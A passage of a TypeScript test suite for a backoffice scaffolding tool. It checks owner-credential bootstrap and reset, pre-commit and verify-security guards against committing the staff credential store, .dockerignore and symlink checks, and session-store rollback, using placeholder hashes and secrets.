      const tempPassword2 = /^BACKOFFICE_OWNER_TEMP_PASSWORD=(.+)$/m.exec(postResetOwnerEnv)?.[1]?.trim() || ''
      assert.ok(tempPassword2.length >= 24 && tempPassword2 !== tempPassword1)

      const resetSnap = JSON.parse(readFileSync(storePath, 'utf8')) as {
        staff: Array<{ id: string; totpSecretHex: string }>
        removedStaffIds: string[]
        revokedStaffBefore: Record<string, number>
      }
      assert.equal(resetSnap.staff[0]?.id, 'bo_owner_02', '--production --reset must allocate a fresh owner ID')
      assert.notEqual(resetSnap.staff[0]?.totpSecretHex, initialTotp, '--production --reset must rotate totpSecretHex')
      assert.ok(resetSnap.removedStaffIds.includes('bo_owner_01'))
      assert.ok(Number(resetSnap.revokedStaffBefore.bo_owner_01) > 0)

      const postResetMod = (await import(`${pathToFileURL(authHarnessTs).href}?afterProdReset=1`)) as typeof preResetMod
      await postResetMod.ensureStaffStateHydrated()
      const postOwner = postResetMod.getStaffAccountByEmail('owner@acme.example')
      assert.equal(postOwner?.id, 'bo_owner_02')
      assert.equal(
        postResetMod.verifyStaffPassword(tempPassword1, postOwner!),
        false,
        'previous owner password must fail authentication after --production --reset'
      )
      assert.equal(
        postResetMod.verifyStaffPassword(tempPassword2, postOwner!),
        true,
        'new owner temporary password must authenticate after --production --reset'
      )
      assert.deepEqual(
        postResetMod.listPasskeyAllowCredentials('bo_owner_01'),
        [],
        'retired owner must have zero allowed passkey credentials after --production --reset'
      )
      const postPasskeyAuth = await postResetMod.verifyStaffPasskeyAssertion(
        buildSignedPasskeyAssertion(3, 'chal_post_reset_2')
      )
      assert.equal(
        postPasskeyAuth,
        null,
        'previous owner passkey assertion must be rejected after --production --reset'
      )
    } finally {
      if (prevStoreEnv === undefined) delete process.env.BACKOFFICE_STAFF_STORE_PATH
      else process.env.BACKOFFICE_STAFF_STORE_PATH = prevStoreEnv
      if (prevUpstashUrl === undefined) delete process.env.UPSTASH_REDIS_REST_URL
      else process.env.UPSTASH_REDIS_REST_URL = prevUpstashUrl
      if (prevUpstashTok === undefined) delete process.env.UPSTASH_REDIS_REST_TOKEN
      else process.env.UPSTASH_REDIS_REST_TOKEN = prevUpstashTok
      if (prevOwnerEmail === undefined) delete process.env.BACKOFFICE_OWNER_EMAIL
      else process.env.BACKOFFICE_OWNER_EMAIL = prevOwnerEmail
      if (prevOwnerHash === undefined) delete process.env.BACKOFFICE_OWNER_PASSWORD_HASH
      else process.env.BACKOFFICE_OWNER_PASSWORD_HASH = prevOwnerHash
    }

    // 3. provision-backoffice.mjs --no-bootstrap-owner must NOT publish credentials from local .eggy-backoffice-staff.json when .env.backoffice-owner.local is absent,
    //    yet MUST honor an explicit BACKOFFICE_OWNER_PASSWORD_HASH override and reject malformed overrides
    rmSync(ownerEnvPath, { force: true })
    rmSync(join(bootDir, '.env'), { force: true })
    await execFileAsync(
      process.execPath,
      [provScriptPath, '--no-vercel', '--no-bootstrap-owner', '--email', 'owner@acme.example'],
      {
        cwd: bootDir,
        encoding: 'utf8',
        env: {
          ...process.env,
          BACKOFFICE_OWNER_PASSWORD_HASH: '',
          BACKOFFICE_OWNER_TOTP_SECRET_HEX: '',
          UPSTASH_REDIS_REST_URL: '',
          UPSTASH_REDIS_REST_TOKEN: '',
        },
      }
    )
    const writtenDotEnv = readFileSync(join(bootDir, '.env'), 'utf8')
    assert.equal(
      /^BACKOFFICE_OWNER_PASSWORD_HASH=/m.test(writtenDotEnv),
      false,
      '--no-bootstrap-owner must omit BACKOFFICE_OWNER_PASSWORD_HASH when .env.backoffice-owner.local is absent'
    )
    assert.equal(
      /^BACKOFFICE_OWNER_TOTP_SECRET_HEX=/m.test(writtenDotEnv),
      false,
      '--no-bootstrap-owner must omit BACKOFFICE_OWNER_TOTP_SECRET_HEX when .env.backoffice-owner.local is absent'
    )

    const explicitOverrideHash = 'scrypt$16384$8$1$explicitsalt01$explicithash01'
    await execFileAsync(
      process.execPath,
      [provScriptPath, '--no-vercel', '--no-bootstrap-owner', '--email', 'owner@acme.example'],
      {
        cwd: bootDir,
        encoding: 'utf8',
        env: {
          ...process.env,
          BACKOFFICE_OWNER_PASSWORD_HASH: explicitOverrideHash,
          UPSTASH_REDIS_REST_URL: '',
          UPSTASH_REDIS_REST_TOKEN: '',
        },
      }
    )
    const escapedOverrideHash = "'scrypt\\$16384\\$8\\$1\\$explicitsalt01\\$explicithash01'"
    assert.ok(
      readFileSync(join(bootDir, '.env'), 'utf8').includes(
        `BACKOFFICE_OWNER_PASSWORD_HASH=${escapedOverrideHash}`
      ),
      '--no-bootstrap-owner must synchronize an explicit BACKOFFICE_OWNER_PASSWORD_HASH override with dotenv-expand $-escaping'
    )
    await assert.rejects(
      () =>
        execFileAsync(
          process.execPath,
          [provScriptPath, '--no-vercel', '--no-bootstrap-owner', '--email', 'owner@acme.example'],
          {
            cwd: bootDir,
            encoding: 'utf8',
            env: {
              ...process.env,
              BACKOFFICE_OWNER_PASSWORD_HASH: 'not-a-scrypt-hash',
              UPSTASH_REDIS_REST_URL: '',
              UPSTASH_REDIS_REST_TOKEN: '',
            },
          }
        ),
      /Invalid BACKOFFICE_OWNER_PASSWORD_HASH/
    )
    rmSync(join(bootDir, '.env'), { force: true })
  } finally {
    await new Promise<void>((resolve) => server.close(() => resolve()))
    rmSync(bootDir, { recursive: true, force: true })
  }
})

test('verify-security.mjs and .githooks/pre-commit protect configured BACKOFFICE_STAFF_STORE_PATH & sidecars without false positives on directory suffixes', async () => {
  const { chmodSync, mkdirSync } = await import('node:fs')
  const { buildVerifySecurityScriptMjs } = await import('../src/blueprints/autopilot-and-tests.ts')
  const { buildPreCommitHookContent } = await import('../src/scaffolding/workflows-and-hooks.ts')
  const repoDir = mkdtempSync(join(tmpdir(), 'eggy-custom-staff-store-guard-'))
  try {
    mkdirSync(join(repoDir, 'scripts'), { recursive: true })
    mkdirSync(join(repoDir, '.githooks'), { recursive: true })
    mkdirSync(join(repoDir, 'data'), { recursive: true })
    mkdirSync(join(repoDir, '.eggy-backoffice-staff.json.old'), { recursive: true })
    writeFileSync(join(repoDir, 'scripts', 'verify-security.mjs'), buildVerifySecurityScriptMjs('demo-app'), 'utf8')
    const hookPath = join(repoDir, '.githooks', 'pre-commit')
    writeFileSync(hookPath, buildPreCommitHookContent(['main', 'dev', 'hotfix', 'release']), 'utf8')
    chmodSync(hookPath, 0o755)
    writeFileSync(join(repoDir, '.env'), 'BACKOFFICE_STAFF_STORE_PATH=data/backoffice-staff.json\n', 'utf8')
    writeFileSync(join(repoDir, '.eggy-backoffice-staff.json.old', 'README.md'), '# docs\n', 'utf8')
    writeFileSync(join(repoDir, 'data', 'backoffice-staff.json'), '{"staff":[]}\n', 'utf8')
    writeFileSync(join(repoDir, 'data', 'backoffice-staff.json.mfa.json'), '{}\n', 'utf8')

    execFileSync('git', ['init', '-b', 'feat/custom-store'], { cwd: repoDir, stdio: 'pipe' })
    execFileSync('git', ['config', 'user.email', 'test@eggy.example'], { cwd: repoDir, stdio: 'pipe' })
    execFileSync('git', ['config', 'user.name', 'Eggy Test'], { cwd: repoDir, stdio: 'pipe' })

    // 1. Directory suffix (.eggy-backoffice-staff.json.old/README.md) must NOT false-positive
    execFileSync('git', ['add', '.eggy-backoffice-staff.json.old/README.md'], { cwd: repoDir, stdio: 'pipe' })
    execFileSync(process.execPath, [join(repoDir, 'scripts', 'verify-security.mjs')], { cwd: repoDir, stdio: 'pipe' })
    execFileSync(hookPath, [], { cwd: repoDir, stdio: 'pipe', env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' } })

    // 2. Configured BACKOFFICE_STAFF_STORE_PATH and its sidecar must be blocked by BOTH pre-commit and verify-security.mjs
    execFileSync('git', ['add', '-f', 'data/backoffice-staff.json.mfa.json'], { cwd: repoDir, stdio: 'pipe' })
    assert.throws(() => {
      execFileSync(hookPath, [], { cwd: repoDir, stdio: 'pipe', env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' } })
    }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
    assert.throws(() => {
      execFileSync(process.execPath, [join(repoDir, 'scripts', 'verify-security.mjs')], { cwd: repoDir, stdio: 'pipe' })
    }, /local runtime staff\/session\/telemetry store must never be tracked in Git/)

    // 3. Both Node branch AND no-Node POSIX shell fallback must normalize absolute in-repo paths (including macOS /var -> /private/var symlinks) & parent-segment paths, and allow outside-repo paths
    const noNodePath = '/usr/bin:/bin'
    writeFileSync(join(repoDir, '.env'), `BACKOFFICE_STAFF_STORE_PATH=${join(repoDir, 'data', 'backoffice-staff.json')}\n`, 'utf8')
    assert.throws(() => {
      execFileSync(hookPath, [], {
        cwd: repoDir,
        stdio: 'pipe',
        env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' },
      })
    }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
    assert.throws(() => {
      execFileSync(process.execPath, [join(repoDir, 'scripts', 'verify-security.mjs')], { cwd: repoDir, stdio: 'pipe' })
    }, /local runtime staff\/session\/telemetry store must never be tracked in Git/)
    assert.throws(() => {
      execFileSync(hookPath, [], {
        cwd: repoDir,
        stdio: 'pipe',
        env: { PATH: noNodePath, HOME: process.env.HOME || repoDir, EGGY_VERIFIERS_ALREADY_RAN: '1' },
      })
    }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
    writeFileSync(join(repoDir, '.env'), 'BACKOFFICE_STAFF_STORE_PATH=apps/../data/backoffice-staff.json\n', 'utf8')
    assert.throws(() => {
      execFileSync(hookPath, [], {
        cwd: repoDir,
        stdio: 'pipe',
        env: { PATH: noNodePath, HOME: process.env.HOME || repoDir, EGGY_VERIFIERS_ALREADY_RAN: '1' },
      })
    }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
    writeFileSync(join(repoDir, '.env'), 'BACKOFFICE_STAFF_STORE_PATH=/var/lib/eggy/outside-staff.json\n', 'utf8')
    execFileSync(hookPath, [], {
      cwd: repoDir,
      stdio: 'pipe',
      env: { PATH: noNodePath, HOME: process.env.HOME || repoDir, EGGY_VERIFIERS_ALREADY_RAN: '1' },
    })

    // 4. Next.js .env.production configured BACKOFFICE_STAFF_STORE_PATH must be blocked by BOTH pre-commit and verify-security.mjs
    mkdirSync(join(repoDir, 'prod-store'), { recursive: true })
    writeFileSync(join(repoDir, 'prod-store', 'staff.json'), '{"staff":[]}\n', 'utf8')
    writeFileSync(join(repoDir, '.env.production'), 'BACKOFFICE_STAFF_STORE_PATH=prod-store/staff.json\n', 'utf8')
    execFileSync('git', ['reset', '--', 'data/backoffice-staff.json.mfa.json'], { cwd: repoDir, stdio: 'pipe' })
    execFileSync('git', ['add', '-f', 'prod-store/staff.json'], { cwd: repoDir, stdio: 'pipe' })
    assert.throws(() => {
      execFileSync(hookPath, [], { cwd: repoDir, stdio: 'pipe', env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' } })
    }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
    assert.throws(() => {
      execFileSync(process.execPath, [join(repoDir, 'scripts', 'verify-security.mjs')], { cwd: repoDir, stdio: 'pipe' })
    }, /local runtime staff\/session\/telemetry store must never be tracked in Git/)

    // 5. Docker build-context exclusion: verify-security.mjs rejects unignored custom store when .dockerignore exists, and passes when excluded
    const { buildBackendDockerignoreContent } = await import('../src/backend-preset.ts')
    execFileSync('git', ['reset', '--', 'prod-store/staff.json'], { cwd: repoDir, stdio: 'pipe' })
    writeFileSync(join(repoDir, '.dockerignore'), buildBackendDockerignoreContent(), 'utf8')
    assert.throws(() => {
      execFileSync(process.execPath, [join(repoDir, 'scripts', 'verify-security.mjs')], { cwd: repoDir, stdio: 'pipe' })
    }, /must exclude configured BACKOFFICE_STAFF_STORE_PATH/)
    const customDockerignore = buildBackendDockerignoreContent({
      backofficeStaffStorePath: 'prod-store/staff.json # local override',
    })
    assert.match(customDockerignore, /^prod-store\/staff\.json$/m)
    assert.match(customDockerignore, /^prod-store\/staff\.json\.\*$/m)
    assert.throws(
      () => buildBackendDockerignoreContent({ backofficeStaffStorePath: '.' }),
      /must not resolve to the Docker build context root/
    )
    writeFileSync(join(repoDir, '.dockerignore'), customDockerignore, 'utf8')
    execFileSync(process.execPath, [join(repoDir, 'scripts', 'verify-security.mjs')], { cwd: repoDir, stdio: 'pipe' })
    rmSync(join(repoDir, '.dockerignore'), { force: true })
    rmSync(join(repoDir, '.env.production'), { force: true })

    // 6. POSIX literal backslash filename (data\staff.json and sub\.env) without Git C-quoting under BOTH Node and no-Node shell fallback
    if (process.platform !== 'win32') {
      const bsStoreName = 'data\\staff.json'
      const bsEnvName = 'sub\\.env'
      writeFileSync(join(repoDir, bsStoreName), '{"staff":[]}\n', 'utf8')
      writeFileSync(join(repoDir, bsEnvName), 'SECRET=1\n', 'utf8')
      writeFileSync(join(repoDir, '.env'), `BACKOFFICE_STAFF_STORE_PATH=${bsStoreName} # inline comment\n`, 'utf8')
      execFileSync('git', ['add', '-f', bsStoreName], { cwd: repoDir, stdio: 'pipe' })
      assert.throws(() => {
        execFileSync(hookPath, [], { cwd: repoDir, stdio: 'pipe', env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' } })
      }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
      assert.throws(() => {
        execFileSync(hookPath, [], {
          cwd: repoDir,
          stdio: 'pipe',
          env: { PATH: noNodePath, HOME: process.env.HOME || repoDir, EGGY_VERIFIERS_ALREADY_RAN: '1' },
        })
      }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
      execFileSync('git', ['reset', '--', bsStoreName], { cwd: repoDir, stdio: 'pipe' })
      execFileSync('git', ['add', '-f', bsEnvName], { cwd: repoDir, stdio: 'pipe' })
      assert.throws(() => {
        execFileSync(hookPath, [], { cwd: repoDir, stdio: 'pipe', env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' } })
      }, /refusing to commit sensitive files/)
      assert.throws(() => {
        execFileSync(hookPath, [], {
          cwd: repoDir,
          stdio: 'pipe',
          env: { PATH: noNodePath, HOME: process.env.HOME || repoDir, EGGY_VERIFIERS_ALREADY_RAN: '1' },
        })
      }, /refusing to commit sensitive files/)
      execFileSync('git', ['reset', '--', bsEnvName], { cwd: repoDir, stdio: 'pipe' })
    }

    // 7. Large commit (>3,500 staged files, ~210 KiB of paths) must pass on stdin without ARG_MAX / E2BIG
    rmSync(join(repoDir, '.env'), { force: true })
    const bulkBlob = execFileSync('git', ['hash-object', '-w', '--stdin'], {
      cwd: repoDir,
      input: 'ok\n',
      encoding: 'utf8',
    }).trim()
    const indexLines: string[] = []
    for (let i = 0; i < 3500; i += 1) {
      indexLines.push(`100644 ${bulkBlob}\tbulk-dir-level-one/bulk-dir-level-two/file-entry-number-${String(i).padStart(4, '0')}.txt`)
    }
    execFileSync('git', ['update-index', '--index-info'], {
      cwd: repoDir,
      input: `${indexLines.join('\n')}\n`,
      stdio: ['pipe', 'pipe', 'pipe'],
    })
    execFileSync(hookPath, [], { cwd: repoDir, stdio: 'pipe', env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' } })

    // 8. Bootstrap inline # comment stripping + legacy ad05d8e pending-owner journal migration & Docker build-context guard
    const boScaffoldMod = await import('../src/blueprints/backoffice-scaffold.ts')
    const bootDir = mkdtempSync(join(tmpdir(), 'eggy-boot-comment-legacy-'))
    try {
      mkdirSync(join(bootDir, 'scripts'), { recursive: true })
      mkdirSync(join(bootDir, 'custom-dir'), { recursive: true })
      const bootScript = join(bootDir, 'scripts', 'bootstrap-backoffice-owner.mjs')
      writeFileSync(
        bootScript,
        boScaffoldMod.buildBackofficeOwnerBootstrapScriptMjs({
          brandName: 'Acme',
          backofficeOrigin: 'https://backoffice.acme.example',
        }),
        'utf8'
      )
      writeFileSync(
        join(bootDir, '.env'),
        'BACKOFFICE_STAFF_STORE_PATH=custom-dir/staff.json # local custom store\n',
        'utf8'
      )
      // Unignored custom store with .dockerignore must fail closed
      writeFileSync(join(bootDir, '.dockerignore'), buildBackendDockerignoreContent(), 'utf8')
      assert.throws(() => {
        execFileSync(process.execPath, [bootScript, '--email', 'owner@acme.example'], {
          cwd: bootDir,
          stdio: 'pipe',
        })
      }, /does not exclude 'custom-dir\/staff\.json'/)

      // Exclude custom store in .dockerignore and verify inline # comment stripping in .env
      writeFileSync(
        join(bootDir, '.dockerignore'),
        buildBackendDockerignoreContent({ backofficeStaffStorePath: 'custom-dir/staff.json' }),
        'utf8'
      )
      const customStoreAbs = join(bootDir, 'custom-dir', 'staff.json')
      execFileSync(process.execPath, [bootScript, '--email', 'owner@acme.example'], {
        cwd: bootDir,
        stdio: 'pipe',
      })
      assert.equal(existsSync(customStoreAbs), true)
      assert.equal(existsSync(join(bootDir, 'custom-dir', 'staff.json # local custom store')), false)

      // 9. Verify sessionServer commits single atomic STAFF_STORE_PATH and reconciles unspent recovery code hashes against receipts
      const sessionFiles = boScaffoldMod.buildRunnableBackofficeAppFiles({
        brandName: 'Acme',
        repoName: 'acme-app',
        description: 'Acme Backoffice',
        defaultTheme: 'dark',
        backofficeOrigin: 'https://backoffice.acme.example',
        prodOrigin: 'https://acme.example',
        shadcn: createDefaultShadcnConfiguration(),
      })
      const sessionServerSrc =
        sessionFiles.find(([p]) => p === 'apps/backoffice/lib/backoffice-session-server.ts')?.[1] || ''
      assert.ok(sessionServerSrc.includes('writeFileAtomicSync(STAFF_STORE_PATH, serializeStaffState())'))
      assert.ok(!sessionServerSrc.includes('MFA_STATE_STORE_PATH'))
      assert.ok(!sessionServerSrc.includes('WEBAUTHN_STORE_PATH'))
      assert.ok(sessionServerSrc.includes('const hasUnspentCodeInStaff = liveAccount.recoveryCodeHashes.some('))
      assert.ok(sessionServerSrc.includes('assertStaffStoreExcludedFromDockerContext(WORKSPACE_ROOT, STAFF_STORE_PATH)'))

      // 10. Single-pass env parsing: quoted literal "data/staff # prod.json" in apps/backoffice/.env must NOT truncate on 2nd pass
      const hashBootDir = mkdtempSync(join(tmpdir(), 'eggy-boot-hash-path-'))
      try {
        mkdirSync(join(hashBootDir, 'scripts'), { recursive: true })
        mkdirSync(join(hashBootDir, 'apps', 'backoffice'), { recursive: true })
        mkdirSync(join(hashBootDir, 'data'), { recursive: true })
        const hashBootScript = join(hashBootDir, 'scripts', 'bootstrap-backoffice-owner.mjs')
        writeFileSync(
          hashBootScript,
          boScaffoldMod.buildBackofficeOwnerBootstrapScriptMjs({
            brandName: 'Acme',
            backofficeOrigin: 'https://backoffice.acme.example',
          }),
          'utf8'
        )
        writeFileSync(
          join(hashBootDir, 'apps', 'backoffice', '.env'),
          'BACKOFFICE_STAFF_STORE_PATH="data/staff # prod.json"\n',
          'utf8'
        )
        execFileSync(process.execPath, [hashBootScript, '--email', 'owner@acme.example'], {
          cwd: hashBootDir,
          stdio: 'pipe',
        })
        assert.equal(existsSync(join(hashBootDir, 'data', 'staff # prod.json')), true)
        assert.equal(existsSync(join(hashBootDir, 'data', 'staff')), false)

        // 10b. Bootstrap readDotEnv must NEVER load inactive-environment Upstash credentials (neither dev<-prod nor prod<-dev)
        writeFileSync(
          join(hashBootDir, '.env.production'),
          'UPSTASH_REDIS_REST_URL=http://127.0.0.1:1\nUPSTASH_REDIS_REST_TOKEN=wrong-prod-tok\n',
          'utf8'
        )
        writeFileSync(
          join(hashBootDir, 'apps', 'backoffice', '.env.production'),
          'UPSTASH_REDIS_REST_URL=http://127.0.0.1:1\nUPSTASH_REDIS_REST_TOKEN=wrong-prod-app-tok\n',
          'utf8'
        )
        execFileSync(process.execPath, [hashBootScript, '--email', 'owner@acme.example'], {
          cwd: hashBootDir,
          stdio: 'pipe',
          env: {
            ...process.env,
            NODE_ENV: 'development',
            UPSTASH_REDIS_REST_URL: '',
            UPSTASH_REDIS_REST_TOKEN: '',
          },
        })
        rmSync(join(hashBootDir, '.env.production'), { force: true })
        rmSync(join(hashBootDir, 'apps', 'backoffice', '.env.production'), { force: true })
        writeFileSync(
          join(hashBootDir, '.env.development'),
          'UPSTASH_REDIS_REST_URL=http://127.0.0.1:1\nUPSTASH_REDIS_REST_TOKEN=wrong-dev-tok\n',
          'utf8'
        )
        writeFileSync(
          join(hashBootDir, 'apps', 'backoffice', '.env.development'),
          'UPSTASH_REDIS_REST_URL=http://127.0.0.1:1\nUPSTASH_REDIS_REST_TOKEN=wrong-dev-app-tok\n',
          'utf8'
        )
        execFileSync(process.execPath, [hashBootScript, '--production', '--email', 'owner@acme.example'], {
          cwd: hashBootDir,
          stdio: 'pipe',
          env: {
            ...process.env,
            NODE_ENV: 'production',
            UPSTASH_REDIS_REST_URL: '',
            UPSTASH_REDIS_REST_TOKEN: '',
          },
        })
        rmSync(join(hashBootDir, '.env.development'), { force: true })
        rmSync(join(hashBootDir, 'apps', 'backoffice', '.env.development'), { force: true })

        // 11. Leaf symlink inside Docker build context pointing outside must be rejected by both bootstrap and verify-security.mjs
        const outsideDir = mkdtempSync(join(tmpdir(), 'eggy-outside-store-'))
        try {
          const outsideTarget = join(outsideDir, 'real-staff.json')
          writeFileSync(outsideTarget, JSON.stringify({ staff: [] }), 'utf8')
          const symlinkStore = join(hashBootDir, 'data', 'link.json')
          symlinkSync(outsideTarget, symlinkStore)
          writeFileSync(join(hashBootDir, '.dockerignore'), buildBackendDockerignoreContent(), 'utf8')
          writeFileSync(
            join(hashBootDir, 'apps', 'backoffice', '.env'),
            'BACKOFFICE_STAFF_STORE_PATH=data/link.json\n',
            'utf8'
          )
          assert.throws(() => {
            execFileSync(process.execPath, [hashBootScript, '--email', 'owner@acme.example'], {
              cwd: hashBootDir,
              stdio: 'pipe',
            })
          }, /symbolic link inside the Docker build context/)

          const verifySecPath = join(hashBootDir, 'scripts', 'verify-security.mjs')
          writeFileSync(verifySecPath, buildVerifySecurityScriptMjs('demo-app'), 'utf8')
          assert.throws(() => {
            execFileSync(process.execPath, [verifySecPath], {
              cwd: hashBootDir,
              stdio: 'pipe',
            })
          }, /symbolic link inside the Docker build context/)
        } finally {
          rmSync(outsideDir, { recursive: true, force: true })
        }
      } finally {
        rmSync(hashBootDir, { recursive: true, force: true })
      }

      // 12. No-Node POSIX sh pre-commit fallback must block staging a symlink target referenced by BACKOFFICE_STAFF_STORE_PATH
      if (process.platform !== 'win32') {
        const symRepoDir = mkdtempSync(join(tmpdir(), 'eggy-hook-sym-target-'))
        try {
          execFileSync('git', ['init', '-b', 'feat/test-sym'], { cwd: symRepoDir, stdio: 'pipe' })
          mkdirSync(join(symRepoDir, 'data'), { recursive: true })
          mkdirSync(join(symRepoDir, 'real-store'), { recursive: true })
          const symHook = join(symRepoDir, 'pre-commit')
          writeFileSync(symHook, buildPreCommitHookContent(['main', 'dev', 'hotfix', 'release']), { mode: 0o755 })
          writeFileSync(join(symRepoDir, 'real-store', 'target.json'), '{"staff":[]}\n', 'utf8')
          symlinkSync('../real-store/target.json', join(symRepoDir, 'data', 'link.json'))
          execFileSync('git', ['add', '-f', 'real-store/target.json'], { cwd: symRepoDir, stdio: 'pipe' })
          assert.throws(() => {
            execFileSync(symHook, [], {
              cwd: symRepoDir,
              stdio: 'pipe',
              env: {
                PATH: noNodePath,
                HOME: process.env.HOME || symRepoDir,
                BACKOFFICE_STAFF_STORE_PATH: 'data/link.json',
                EGGY_VERIFIERS_ALREADY_RAN: '1',
              },
            })
          }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
        } finally {
          rmSync(symRepoDir, { recursive: true, force: true })
        }
      }

      // 13. Behavioral sidecar failure rollback & idempotent removeStaffMember retry in emitted backoffice-session-server.ts
      const sessDir = mkdtempSync(join(tmpdir(), 'eggy-session-rollback-'))
      try {
        const { pathToFileURL } = await import('node:url')
        const bodyStartIdx = sessionServerSrc.indexOf('export const BACKOFFICE_SESSION_COOKIE')
        assert.ok(bodyStartIdx > 0, 'sessionServerSrc must export BACKOFFICE_SESSION_COOKIE')
        const stubbedSessionSrc =
          `import { createHash, createHmac, createPublicKey, randomBytes, randomUUID, timingSafeEqual, verify as verifyCryptoSignature } from 'node:crypto'\n` +
          `import { resolveMx as dnsResolveMx } from 'node:dns/promises'\n` +
          `import { closeSync, existsSync, lstatSync, openSync, readFileSync, realpathSync, renameSync as rawRenameSync, statSync, unlinkSync, writeFileSync } from 'node:fs'\n` +
          `const renameSync = (src: string, dest: string) => {\n` +
          `  if (process.env.TEST_FAIL_WEBAUTHN_RENAME === '1' && dest.endsWith('.webauthn.json')) {\n` +
          `    throw Object.assign(new Error('Injected WebAuthn sidecar rename failure'), { code: 'EIO' })\n` +
          `  }\n` +
          `  return rawRenameSync(src, dest)\n` +
          `}\n` +
          `import { basename, dirname, isAbsolute, join, relative, resolve } from 'node:path'\n` +
          `const cache = <T extends (...args: any[]) => any>(fn: T): T => fn\n` +
          `const cookies = async () => ({ get: () => undefined, set: () => {}, delete: () => {} })\n` +
          `const NextResponse = { json: (body: unknown, init?: { status?: number }) => ({ body, status: init?.status ?? 200 }) }\n` +
          `const generateNumericOtpCode = () => '123456'\n` +
          `const generateRecoveryCodes = () => ['AAAA-BBBB', 'CCCC-DDDD']\n` +
          `const generateTotpSecretHex = () => '0123456789abcdef0123456789abcdef01234567'\n` +
          `const hashPasswordScrypt = (pw: string) => 'scrypt$16384$8$1$00112233445566778899aabbccddeeff$' + Buffer.from(pw).toString('hex').padEnd(128, '0').slice(0, 128)\n` +
          `const hashRecoveryCode = (c: string) => createHash('sha256').update(c).digest('hex')\n` +
          `const isSameOriginRequest = () => true\n` +
          `const signHmacSessionToken = () => 'tok'\n` +
          `const verifyHmacSessionToken = () => null\n` +
          `const verifyPasswordScrypt = () => true\n` +
          `const verifyTotpCode = () => ({ valid: true, matchedStep: 1 })\n` +
          `const createInitialBackofficeSnapshot = () => ({ staff: [], users: [], cookies: [], cookieSessions: [], cookieReceipts: [], emails: [], alerts: [], watchdogServices: [], tickets: [], incidents: [], audits: [], notifications: [] } as any)\n` +
          `type BackofficeActiveSessionCookieRow = any\n` +
          `type BackofficeAuditRow = any\n` +
          `type BackofficeCookieConsentRow = any\n` +
          `type BackofficeCookieReceiptRow = any\n` +
          `type BackofficeEmailRow = any\n` +
          `type BackofficeSnapshot = any\n` +
          `type BackofficeStaffRow = any\n` +
          `type BackofficeThirdPartyAlertRow = any\n` +
          `type BackofficeThirdPartyWatchdogRow = any\n` +
          `type BackofficeUserRow = any\n` +
          `type BackofficeViewer = any\n` +
          `type PhoneOtpChannel = 'whatsapp' | 'telegram' | 'sms'\n` +
          `type StaffRole = 'superadmin' | 'admin' | 'support' | 'readonly'\n` +
          `const resolveBackofficeOrigin = () => 'https://backoffice.acme.example'\n` +
          `const SITE_NAME = 'Acme Backoffice'\n` +
          `void dnsResolveMx; void createHmac; void createPublicKey; void timingSafeEqual; void verifyCryptoSignature; void cookies; void NextResponse; void generateNumericOtpCode; void generateRecoveryCodes; void generateTotpSecretHex; void hashRecoveryCode; void isSameOriginRequest; void signHmacSessionToken; void verifyHmacSessionToken; void verifyPasswordScrypt; void verifyTotpCode; void createInitialBackofficeSnapshot; void resolveBackofficeOrigin\n` +
          sessionServerSrc.slice(bodyStartIdx)
        const tempSessionTs = join(sessDir, 'session-server-harness.ts')
        writeFileSync(tempSessionTs, stubbedSessionSrc, 'utf8')
        const customStorePath = join(sessDir, 'staff-store.json')
        const mfaDirObstacle = `${customStorePath}.mfa.json`
        const waDirObstacle = `${customStorePath}.webauthn.json`
        const seedOwner = {
          id: 'bo_owner_01',
          name: 'Owner',
          username: 'owner',
          email: 'owner@acme.example',
          role: 'superadmin',
          passwordHash:
            'scrypt$16384$8$1$00112233445566778899aabbccddeeff$11223344556677889900aabbccddeeff11223344556677889900aabbccddeeff11223344556677889900aabbccddeeff11223344556677889900aabbccddeeff',
          mustChangePassword: false,
          totpEnabled: true,
          totpIssuer: 'Acme Backoffice',
          totpSecretHex: '0123456789abcdef0123456789abcdef01234567',
          recoveryCodeHashes: [],
          passkeys: [],
          phoneE164: '',
          verifiedPhoneChannels: [],
          createdAt: '2026-01-01T00:00:00.000Z',
          updatedAt: '2026-01-01T00:00:00.000Z',
        }
        const seedSupport = {
          ...seedOwner,
          id: 'bo_staff_02',
          name: 'Support',
          username: 'support',
          email: 'support@acme.example',
          role: 'support',
        }
        writeFileSync(
          customStorePath,
          JSON.stringify({ staff: [seedOwner, seedSupport], removedStaffIds: [] }),
          'utf8'
        )
        // Seed a valid WebAuthn sidecar keyed by staffId; leave MFA sidecar absent
        writeFileSync(
          waDirObstacle,
          JSON.stringify({
            bo_staff_02: [
              {
                id: 'cred_initial',
                credentialId: 'cred_initial',
                label: 'Laptop',
                publicKeySpkiBase64: 'abc',
                counter: 0,
                createdAt: '2026-01-01T00:00:00.000Z',
              },
            ],
          }),
          'utf8'
        )

        const prevStoreEnv = process.env.BACKOFFICE_STAFF_STORE_PATH
        const prevOwnerEmail = process.env.BACKOFFICE_OWNER_EMAIL
        const prevOwnerHash = process.env.BACKOFFICE_OWNER_PASSWORD_HASH
        const prevFailWa = process.env.TEST_FAIL_WEBAUTHN_RENAME
        process.env.BACKOFFICE_STAFF_STORE_PATH = customStorePath
        process.env.BACKOFFICE_OWNER_EMAIL = 'owner@acme.example'
        process.env.BACKOFFICE_OWNER_PASSWORD_HASH = seedOwner.passwordHash
        delete process.env.TEST_FAIL_WEBAUTHN_RENAME
        try {
          const sessMod = (await import(pathToFileURL(tempSessionTs).href)) as {
            inviteStaffMember: (
              input: { name: string; email: string; role: string },
              actorEmail: string,
              actorRole?: string
            ) => Promise<{ staff: { id: string; email: string } }>
